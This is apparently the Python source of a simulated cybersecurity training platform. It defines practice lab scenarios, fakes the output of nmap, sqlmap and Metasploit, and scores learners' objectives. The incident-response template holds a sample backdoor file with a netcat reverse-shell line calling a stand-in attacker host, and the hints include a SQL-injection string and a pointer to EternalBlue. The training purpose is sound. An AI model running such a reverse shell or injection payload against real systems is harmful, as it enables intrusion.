"""
Virtual Lab Manager Service
Manages virtual lab environments without Docker - uses simulation and sandboxed execution
"""
import asyncio
import uuid
import json
from datetime import datetime, timedelta
from typing import Optional, Dict, List, Any
from enum import Enum
from dataclasses import dataclass, field, asdict
import hashlib
import secrets


class LabType(str, Enum):
    WEB_SECURITY = "web_security"
    NETWORK_SECURITY = "network_security"
    MALWARE_ANALYSIS = "malware_analysis"
    FORENSICS = "forensics"
    CRYPTOGRAPHY = "cryptography"
    REVERSE_ENGINEERING = "reverse_engineering"
    SOCIAL_ENGINEERING = "social_engineering"
    INCIDENT_RESPONSE = "incident_response"


class LabStatus(str, Enum):
    CREATING = "creating"
    RUNNING = "running"
    PAUSED = "paused"
    STOPPED = "stopped"
    FAILED = "failed"
    EXPIRED = "expired"


@dataclass
class VirtualMachine:
    """Represents a simulated virtual machine in the lab"""
    id: str
    name: str
    os: str
    ip_address: str
    role: str  # "attacker", "target", "defender"
    services: List[Dict[str, Any]] = field(default_factory=list)
    vulnerabilities: List[str] = field(default_factory=list)
    is_compromised: bool = False
    shell_history: List[str] = field(default_factory=list)
    files: Dict[str, str] = field(default_factory=dict)


@dataclass
class LabSession:
    """Represents a virtual lab session"""
    id: str
    user_id: str
    lab_type: LabType
    name: str
    description: str
    status: LabStatus
    machines: List[VirtualMachine] = field(default_factory=list)
    network_topology: Dict[str, Any] = field(default_factory=dict)
    objectives: List[Dict[str, Any]] = field(default_factory=list)
    completed_objectives: List[str] = field(default_factory=list)
    hints_used: int = 0
    score: int = 0
    max_score: int = 100
    created_at: datetime = field(default_factory=datetime.utcnow)
    started_at: Optional[datetime] = None
    expires_at: Optional[datetime] = None
    command_history: List[Dict[str, Any]] = field(default_factory=list)
    flags_found: List[str] = field(default_factory=list)

    def to_dict(self) -> Dict[str, Any]:
        data = asdict(self)
        data['lab_type'] = self.lab_type.value
        data['status'] = self.status.value
        data['created_at'] = self.created_at.isoformat() if self.created_at else None
        data['started_at'] = self.started_at.isoformat() if self.started_at else None
        data['expires_at'] = self.expires_at.isoformat() if self.expires_at else None
        return data


class LabManager:
    """Manages virtual lab environments"""

    # Lab templates with pre-configured scenarios
    LAB_TEMPLATES = {
        LabType.WEB_SECURITY: {
            "name": "Web Application Security Lab",
            "description": "Practice exploiting and defending web applications",
            "duration_hours": 2,
            "max_score": 100,
            "machines": [
                {
                    "name": "attacker-kali",
                    "os": "Kali Linux 2024.1",
                    "ip_address": "10.0.0.10",
                    "role": "attacker",
                    "services": [
                        {"name": "ssh", "port": 22},
                        {"name": "burp-suite", "port": 8080}
                    ]
                },
                {
                    "name": "vulnerable-webapp",
                    "os": "Ubuntu 22.04",
                    "ip_address": "10.0.0.20",
                    "role": "target",
                    "services": [
                        {"name": "apache", "port": 80, "version": "2.4.41"},
                        {"name": "mysql", "port": 3306, "version": "8.0.25"},
                        {"name": "ssh", "port": 22}
                    ],
                    "vulnerabilities": [
                        "CVE-2024-SQL-INJECTION",
                        "CVE-2024-XSS-REFLECTED",
                        "CVE-2024-IDOR",
                        "CVE-2024-FILE-UPLOAD"
                    ],
                    "files": {
                        "/var/www/html/login.php": "<?php // Vulnerable login form",
                        "/var/www/html/upload.php": "<?php // Vulnerable file upload",
                        "/var/www/html/config.php": "<?php $db_pass = 'admin123';",
                        "/root/flag.txt": "FLAG{w3b_s3cur1ty_m4st3r}"
                    }
                }
            ],
            "objectives": [
                {"id": "obj1", "title": "SQL Injection", "description": "Bypass login using SQL injection", "points": 20, "hint": "Try ' OR '1'='1"},
                {"id": "obj2", "title": "XSS Attack", "description": "Execute a reflected XSS attack", "points": 15, "hint": "Check the search parameter"},
                {"id": "obj3", "title": "File Upload", "description": "Upload a malicious file", "points": 25, "hint": "Bypass extension checks"},
                {"id": "obj4", "title": "Privilege Escalation", "description": "Get root access", "points": 30, "hint": "Check SUID binaries"},
                {"id": "obj5", "title": "Capture the Flag", "description": "Find the flag file", "points": 10, "hint": "Check /root directory"}
            ]
        },
        LabType.NETWORK_SECURITY: {
            "name": "Network Security Lab",
            "description": "Practice network reconnaissance and exploitation",
            "duration_hours": 3,
            "max_score": 150,
            "machines": [
                {
                    "name": "attacker-kali",
                    "os": "Kali Linux 2024.1",
                    "ip_address": "192.168.1.10",
                    "role": "attacker",
                    "services": [
                        {"name": "ssh", "port": 22},
                        {"name": "metasploit", "port": 4444}
                    ]
                },
                {
                    "name": "target-router",
                    "os": "OpenWRT 22.03",
                    "ip_address": "192.168.1.1",
                    "role": "target",
                    "services": [
                        {"name": "ssh", "port": 22},
                        {"name": "http", "port": 80},
                        {"name": "telnet", "port": 23}
                    ],
                    "vulnerabilities": ["CVE-2024-ROUTER-DEFAULT-CREDS"]
                },
                {
                    "name": "target-server",
                    "os": "Windows Server 2019",
                    "ip_address": "192.168.1.100",
                    "role": "target",
                    "services": [
                        {"name": "smb", "port": 445},
                        {"name": "rdp", "port": 3389},
                        {"name": "http", "port": 80}
                    ],
                    "vulnerabilities": [
                        "CVE-2017-0144",  # EternalBlue
                        "CVE-2024-WEAK-SMB"
                    ],
                    "files": {
                        "C:\\Users\\Admin\\Desktop\\secret.txt": "FLAG{n3tw0rk_pwn3d}",
                        "C:\\Users\\Admin\\Documents\\passwords.txt": "admin:P@ssw0rd123"
                    }
                }
            ],
            "objectives": [
                {"id": "obj1", "title": "Network Discovery", "description": "Identify all hosts on the network", "points": 15, "hint": "Use nmap for scanning"},
                {"id": "obj2", "title": "Service Enumeration", "description": "Identify all running services", "points": 20, "hint": "nmap -sV"},
                {"id": "obj3", "title": "Router Access", "description": "Gain access to the router", "points": 25, "hint": "Check default credentials"},
                {"id": "obj4", "title": "SMB Exploitation", "description": "Exploit SMB vulnerability", "points": 40, "hint": "EternalBlue"},
                {"id": "obj5", "title": "Lateral Movement", "description": "Move from router to server", "points": 30, "hint": "Use captured credentials"},
                {"id": "obj6", "title": "Data Exfiltration", "description": "Extract the secret file", "points": 20, "hint": "Check Desktop folder"}
            ]
        },
        LabType.MALWARE_ANALYSIS: {
            "name": "Malware Analysis Lab",
            "description": "Analyze malware samples in a safe environment",
            "duration_hours": 2,
            "max_score": 100,
            "machines": [
                {
                    "name": "analysis-vm",
                    "os": "Windows 10 Sandbox",
                    "ip_address": "10.0.0.50",
                    "role": "analyzer",
                    "services": [
                        {"name": "ida-pro", "port": 0},
                        {"name": "x64dbg", "port": 0},
                        {"name": "wireshark", "port": 0}
                    ],
                    "files": {
                        "C:\\Samples\\malware.exe": "[BINARY_SAMPLE]",
                        "C:\\Samples\\malware.dll": "[DLL_SAMPLE]"
                    }
                }
            ],
            "objectives": [
                {"id": "obj1", "title": "Static Analysis", "description": "Extract strings and imports", "points": 20, "hint": "Use strings and PE analysis"},
                {"id": "obj2", "title": "Dynamic Analysis", "description": "Observe runtime behavior", "points": 25, "hint": "Use Process Monitor"},
                {"id": "obj3", "title": "C2 Identification", "description": "Find Command & Control server", "points": 30, "hint": "Check network traffic"},
                {"id": "obj4", "title": "IOC Extraction", "description": "Extract Indicators of Compromise", "points": 25, "hint": "Look for file hashes, IPs, domains"}
            ]
        },
        LabType.FORENSICS: {
            "name": "Digital Forensics Lab",
            "description": "Investigate security incidents and recover evidence",
            "duration_hours": 3,
            "max_score": 120,
            "machines": [
                {
                    "name": "forensics-workstation",
                    "os": "SIFT Workstation",
                    "ip_address": "10.0.0.100",
                    "role": "analyzer",
                    "services": [
                        {"name": "autopsy", "port": 9999},
                        {"name": "volatility", "port": 0}
                    ],
                    "files": {
                        "/cases/disk.img": "[DISK_IMAGE]",
                        "/cases/memory.dmp": "[MEMORY_DUMP]",
                        "/cases/network.pcap": "[PCAP_FILE]"
                    }
                }
            ],
            "objectives": [
                {"id": "obj1", "title": "Timeline Analysis", "description": "Create incident timeline", "points": 25, "hint": "Check file timestamps"},
                {"id": "obj2", "title": "Deleted File Recovery", "description": "Recover deleted evidence", "points": 30, "hint": "Use file carving"},
                {"id": "obj3", "title": "Memory Analysis", "description": "Analyze memory dump", "points": 35, "hint": "Use Volatility"},
                {"id": "obj4", "title": "Network Analysis", "description": "Analyze network traffic", "points": 30, "hint": "Check PCAP for exfiltration"}
            ]
        },
        LabType.CRYPTOGRAPHY: {
            "name": "Cryptography Challenge Lab",
            "description": "Break encryption and solve crypto challenges",
            "duration_hours": 2,
            "max_score": 100,
            "machines": [
                {
                    "name": "crypto-workstation",
                    "os": "Ubuntu 22.04",
                    "ip_address": "10.0.0.30",
                    "role": "analyzer",
                    "services": [
                        {"name": "python3", "port": 0},
                        {"name": "openssl", "port": 0}
                    ],
                    "files": {
                        "/challenges/caesar.txt": "KHOOR ZRUOG",
                        "/challenges/xor.bin": "[XOR_ENCRYPTED]",
                        "/challenges/rsa_weak.pem": "[WEAK_RSA_KEY]",
                        "/challenges/hash.txt": "5d41402abc4b2a76b9719d911017c592"
                    }
                }
            ],
            "objectives": [
                {"id": "obj1", "title": "Caesar Cipher", "description": "Decrypt the Caesar cipher", "points": 15, "hint": "Try shifting letters"},
                {"id": "obj2", "title": "XOR Challenge", "description": "Break XOR encryption", "points": 25, "hint": "Frequency analysis"},
                {"id": "obj3", "title": "Weak RSA", "description": "Exploit weak RSA key", "points": 35, "hint": "Factor the modulus"},
                {"id": "obj4", "title": "Hash Cracking", "description": "Crack the hash", "points": 25, "hint": "Common password"}
            ]
        },
        LabType.INCIDENT_RESPONSE: {
            "name": "Incident Response Lab",
            "description": "Respond to a simulated security incident",
            "duration_hours": 3,
            "max_score": 150,
            "machines": [
                {
                    "name": "soc-workstation",
                    "os": "Windows 10",
                    "ip_address": "10.0.0.5",
                    "role": "defender",
                    "services": [
                        {"name": "siem", "port": 9200},
                        {"name": "ticketing", "port": 8080}
                    ]
                },
                {
                    "name": "compromised-server",
                    "os": "Ubuntu 20.04",
                    "ip_address": "10.0.0.50",
                    "role": "target",
                    "services": [
                        {"name": "apache", "port": 80},
                        {"name": "ssh", "port": 22}
                    ],
                    "files": {
                        "/var/log/auth.log": "[AUTH_LOGS_WITH_BRUTE_FORCE]",
                        "/var/log/apache2/access.log": "[WEB_LOGS_WITH_INJECTION]",
                        "/tmp/.hidden/backdoor.sh": "#!/bin/bash\nnc -e /bin/bash attacker.com 4444"
                    }
                }
            ],
            "objectives": [
                {"id": "obj1", "title": "Detection", "description": "Identify the initial compromise", "points": 25, "hint": "Check auth logs"},
                {"id": "obj2", "title": "Containment", "description": "Isolate the compromised system", "points": 30, "hint": "Block network access"},
                {"id": "obj3", "title": "Eradication", "description": "Remove the threat", "points": 35, "hint": "Find and remove backdoor"},
                {"id": "obj4", "title": "Recovery", "description": "Restore normal operations", "points": 30, "hint": "Patch vulnerabilities"},
                {"id": "obj5", "title": "Lessons Learned", "description": "Document the incident", "points": 30, "hint": "Create incident report"}
            ]
        }
    }

    def __init__(self):
        self._sessions: Dict[str, LabSession] = {}
        self._user_sessions: Dict[str, List[str]] = {}  # user_id -> list of session_ids

    async def create_lab(
        self,
        user_id: str,
        lab_type: LabType,
        custom_config: Optional[Dict[str, Any]] = None
    ) -> LabSession:
        """Create a new virtual lab session"""
        template = self.LAB_TEMPLATES.get(lab_type)
        if not template:
            raise ValueError(f"Unknown lab type: {lab_type}")

        session_id = str(uuid.uuid4())

        # Create virtual machines from template
        machines = []
        for machine_config in template["machines"]:
            vm = VirtualMachine(
                id=str(uuid.uuid4()),
                name=machine_config["name"],
                os=machine_config["os"],
                ip_address=machine_config["ip_address"],
                role=machine_config["role"],
                services=machine_config.get("services", []),
                vulnerabilities=machine_config.get("vulnerabilities", []),
                files=machine_config.get("files", {})
            )
            machines.append(vm)

        # Create network topology
        network_topology = {
            "subnets": [
                {"name": "lab-network", "cidr": "10.0.0.0/24", "gateway": "10.0.0.1"}
            ],
            "connections": [
                {"from": m.ip_address, "to": "10.0.0.1"} for m in machines
            ],
            "firewall_rules": [
                {"action": "allow", "from": "10.0.0.10", "to": "any", "port": "any"},
                {"action": "deny", "from": "any", "to": "external", "port": "any"}
            ]
        }

        # Create session
        session = LabSession(
            id=session_id,
            user_id=user_id,
            lab_type=lab_type,
            name=template["name"],
            description=template["description"],
            status=LabStatus.CREATING,
            machines=machines,
            network_topology=network_topology,
            objectives=template["objectives"],
            max_score=template["max_score"],
            expires_at=datetime.utcnow() + timedelta(hours=template["duration_hours"])
        )

        # Store session
        self._sessions[session_id] = session
        if user_id not in self._user_sessions:
            self._user_sessions[user_id] = []
        self._user_sessions[user_id].append(session_id)

        # Simulate lab creation (would be async in real implementation)
        await asyncio.sleep(0.5)
        session.status = LabStatus.RUNNING
        session.started_at = datetime.utcnow()

        return session

    async def get_lab(self, session_id: str) -> Optional[LabSession]:
        """Get lab session by ID"""
        return self._sessions.get(session_id)

    async def get_user_labs(self, user_id: str) -> List[LabSession]:
        """Get all lab sessions for a user"""
        session_ids = self._user_sessions.get(user_id, [])
        return [self._sessions[sid] for sid in session_ids if sid in self._sessions]

    async def execute_command(
        self,
        session_id: str,
        machine_name: str,
        command: str
    ) -> Dict[str, Any]:
        """Execute a command in the virtual lab"""
        session = self._sessions.get(session_id)
        if not session:
            raise ValueError("Session not found")

        if session.status != LabStatus.RUNNING:
            raise ValueError("Lab is not running")

        # Find the target machine
        machine = next((m for m in session.machines if m.name == machine_name), None)
        if not machine:
            raise ValueError(f"Machine {machine_name} not found")

        # Record command in history
        session.command_history.append({
            "timestamp": datetime.utcnow().isoformat(),
            "machine": machine_name,
            "command": command
        })
        machine.shell_history.append(command)

        # Simulate command execution
        output = await self._simulate_command(session, machine, command)

        # Check for objective completion
        await self._check_objectives(session, machine, command, output)

        return {
            "output": output,
            "machine": machine_name,
            "exit_code": 0,
            "objectives_completed": session.completed_objectives,
            "score": session.score
        }

    async def _simulate_command(
        self,
        session: LabSession,
        machine: VirtualMachine,
        command: str
    ) -> str:
        """Simulate command execution and return output"""
        cmd_lower = command.lower().strip()

        # Network scanning commands
        if "nmap" in cmd_lower:
            return self._simulate_nmap(session, command)

        # File operations
        if cmd_lower.startswith("cat ") or cmd_lower.startswith("type "):
            filename = command.split(" ", 1)[1].strip()
            if filename in machine.files:
                content = machine.files[filename]
                # Check for flag capture
                if "FLAG{" in content:
                    flag = content[content.find("FLAG{"):content.find("}")+1]
                    if flag not in session.flags_found:
                        session.flags_found.append(flag)
                return content
            return f"cat: {filename}: No such file or directory"

        if cmd_lower.startswith("ls ") or cmd_lower == "ls":
            path = command.split(" ", 1)[1].strip() if " " in command else "."
            files = [f for f in machine.files.keys() if f.startswith(path) or path == "."]
            return "\n".join(files) if files else "."

        # SQL injection simulation
        if "sqlmap" in cmd_lower or ("'" in cmd_lower and "select" in cmd_lower):
            if "CVE-2024-SQL-INJECTION" in machine.vulnerabilities:
                return "[+] SQL Injection successful!\n[+] Dumped database:\nusers: admin:admin123, user:password123\nFLAG{sql_1nj3ct10n_m4st3r}"

        # SSH/connection commands
        if cmd_lower.startswith("ssh "):
            target_ip = command.split("@")[-1].split()[0] if "@" in command else command.split()[-1]
            target_machine = next((m for m in session.machines if m.ip_address == target_ip), None)
            if target_machine:
                return f"Connected to {target_machine.name} ({target_ip})\nLast login: {datetime.utcnow().strftime('%c')}"
            return f"ssh: connect to host {target_ip} port 22: Connection refused"

        # Metasploit simulation
        if "msfconsole" in cmd_lower or "exploit" in cmd_lower:
            return "[*] Starting Metasploit Framework...\nmsf6 > "

        if "eternalblue" in cmd_lower.lower():
            target = next((m for m in session.machines if "CVE-2017-0144" in m.vulnerabilities), None)
            if target:
                target.is_compromised = True
                return f"[+] Exploit successful!\n[+] Meterpreter session opened\nmeterpreter > "

        # Help command
        if cmd_lower in ["help", "?"]:
            return """Available commands:
- nmap [options] <target>  : Network scanning
- ssh user@host            : Connect to remote host
- cat/type <file>          : Read file contents
- ls/dir [path]            : List directory
- sqlmap <options>         : SQL injection testing
- msfconsole               : Start Metasploit
- hydra <options>          : Password cracking
- nikto <options>          : Web vulnerability scanner
- dirb <url>               : Directory bruteforce"""

        # Generic response for other commands
        return f"$ {command}\nCommand executed successfully."

    def _simulate_nmap(self, session: LabSession, command: str) -> str:
        """Simulate nmap scan output"""
        output = ["Starting Nmap 7.94 scan"]

        for machine in session.machines:
            if machine.role == "target":
                output.append(f"\nNmap scan report for {machine.name} ({machine.ip_address})")
                output.append(f"Host is up (0.001s latency).")
                output.append("PORT     STATE SERVICE         VERSION")
                for service in machine.services:
                    version = service.get("version", "")
                    output.append(f"{service['port']}/tcp  open  {service['name']:15} {version}")

        output.append(f"\nNmap done: {len(session.machines)} IP addresses scanned")
        return "\n".join(output)

    async def _check_objectives(
        self,
        session: LabSession,
        machine: VirtualMachine,
        command: str,
        output: str
    ):
        """Check if any objectives have been completed"""
        cmd_lower = command.lower()

        for obj in session.objectives:
            if obj["id"] in session.completed_objectives:
                continue

            completed = False

            # Check objective conditions
            if obj["id"] == "obj1" and "nmap" in cmd_lower and "Host is up" in output:
                completed = True
            elif obj["id"] == "obj2" and "-sV" in cmd_lower and "VERSION" in output:
                completed = True
            elif "sql" in obj["title"].lower() and "SQL Injection successful" in output:
                completed = True
            elif "xss" in obj["title"].lower() and "<script>" in cmd_lower:
                completed = True
            elif "flag" in obj["title"].lower() and any(f in output for f in session.flags_found):
                completed = True
            elif machine.is_compromised and "exploit" in obj["title"].lower():
                completed = True

            if completed:
                session.completed_objectives.append(obj["id"])
                session.score += obj["points"]

    async def get_hint(self, session_id: str, objective_id: str) -> str:
        """Get hint for an objective (costs points)"""
        session = self._sessions.get(session_id)
        if not session:
            raise ValueError("Session not found")

        obj = next((o for o in session.objectives if o["id"] == objective_id), None)
        if not obj:
            raise ValueError("Objective not found")

        # Deduct points for using hint
        hint_cost = 5
        session.score = max(0, session.score - hint_cost)
        session.hints_used += 1

        return obj.get("hint", "No hint available")

    async def reset_lab(self, session_id: str) -> LabSession:
        """Reset lab to initial state"""
        session = self._sessions.get(session_id)
        if not session:
            raise ValueError("Session not found")

        # Reset all machines
        for machine in session.machines:
            machine.is_compromised = False
            machine.shell_history = []

        # Reset progress
        session.completed_objectives = []
        session.flags_found = []
        session.command_history = []
        session.score = 0
        session.hints_used = 0
        session.status = LabStatus.RUNNING

        return session

    async def stop_lab(self, session_id: str) -> bool:
        """Stop a lab session"""
        session = self._sessions.get(session_id)
        if not session:
            return False

        session.status = LabStatus.STOPPED
        return True

    async def delete_lab(self, session_id: str) -> bool:
        """Delete a lab session"""
        if session_id not in self._sessions:
            return False

        session = self._sessions[session_id]
        del self._sessions[session_id]

        if session.user_id in self._user_sessions:
            self._user_sessions[session.user_id].remove(session_id)

        return True

    def get_available_lab_types(self) -> List[Dict[str, Any]]:
        """Get list of available lab types"""
        return [
            {
                "type": lab_type.value,
                "name": template["name"],
                "description": template["description"],
                "duration_hours": template["duration_hours"],
                "max_score": template["max_score"],
                "objectives_count": len(template["objectives"])
            }
            for lab_type, template in self.LAB_TEMPLATES.items()
        ]


# Global instance
lab_manager = LabManager()
